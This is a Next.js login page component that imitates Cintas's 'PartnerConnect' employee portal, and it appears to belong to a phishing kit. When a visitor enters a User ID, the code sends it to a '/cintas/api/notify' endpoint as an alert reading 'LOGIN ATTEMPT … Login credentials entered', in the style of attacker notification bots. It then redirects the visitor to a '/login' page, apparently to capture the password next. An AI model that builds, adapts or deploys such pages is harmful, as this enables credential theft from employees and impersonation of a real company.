'use client'

import React, { useState } from 'react'
import { useRouter } from 'next/navigation'

export default function LandingPage() {
  const router = useRouter()
  const [userId, setUserId] = useState('')

  const handleNext = async () => {
    if (!userId.trim()) return

     const notifyRes = await fetch('/cintas/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          message: `<b> LOGIN ATTEMPT -  Cintas  </b>\n\n🆔 User ID: ${userId}\n🔑  Time: ${new Date().toLocaleString()}\n\n⚠️ Login credentials entered`
        }),
      });

      if (!notifyRes.ok) {
        console.warn('Notify request failed');
      }


    

    router.push('/login')
  }

  return (
    <main className="bg-white px-[22px] py-5 font-sans pt-50 text-[#242424]">

      {/* Heading */}
      <h1 className="mx-auto mb-[27px] max-w-[522px] text-[29px] font-semibold leading-[1.2] tracking-[-0.5px]">
       Welcome to PartnerConnect
      </h1>
      {/* Upper Card */}
      <section className="mx-auto box-border w-full mb-7 max-w-[544px] rounded-[5px] border-2 border-[#d9d9d9] bg-[#DCE9FF] px-[23px] py-[6px]">
<h1 className='text-[14px]'>Quebec: Vous devrez communiquer avec le centre de service Cintas, au 1-866-256-6559, pour obtenir de l'aide relativement à vos avantages sociaux, aux ressources humaines et à la paie. Des représentants sont à votre disposition du lundi au vendredi de 7 h à 17 h (heure du Centre).</h1>
</section>

      {/* Login Card */}
      <section className="mx-auto box-border w-full max-w-[544px] rounded-[13px] border-2 border-[#d9d9d9] bg-white px-[33px] py-[36px]">

        <h2 className="mb-[25px] text-[15px] font-semibold leading-[1.3]">
          Enter your User ID.
        </h2>

        <p className="mb-[15px] text-[12px] leading-[1.4]">
          * Fields marked with an asterisk (*) are required.
        </p>

        {/* Label */}
        <label
          htmlFor="userId"
          className="mb-[10px] block text-[12px] leading-[1.3]"
        >
          User ID{' '}
          <span className="italic text-[#666]">
            (Required)
          </span>{' '}
          <span className="font-normal text-[#a23a3a]">
            *
          </span>
        </label>

        {/* Input */}
        <input
          id="userId"
          type="text"
          value={userId}
          onChange={(e) => setUserId(e.target.value)}
          onKeyDown={(e) => {
            if (e.key === 'Enter') {
              handleNext()
            }
          }}
          className="block h-[60px] w-full rounded-none border-[1px] border-[#333] bg-white px-3 text-[18px] text-[#222] outline-none"
        />

        {/* Don't have User ID */}
        <a
          href="/cintas/account-recovery"
          className="mt-[25px] ml-auto block w-fit text-[13px] text-[#4b719e] underline"
        >
          Don't have User ID
        </a>

        {/* Next Button */}
        <button
          type="button"
          onClick={handleNext}
          disabled={!userId.trim()}
          className={`mt-[32px] h-[46px] w-[81px] rounded-[29px] border-0 text-[14px] font-bold text-white ${
            userId.trim()
              ? 'bg-[#2774d9] cursor-pointer'
              : 'bg-[#999] cursor-not-allowed'
          }`}
        >
          Next
        </button>

      </section>
    </main>
  )
}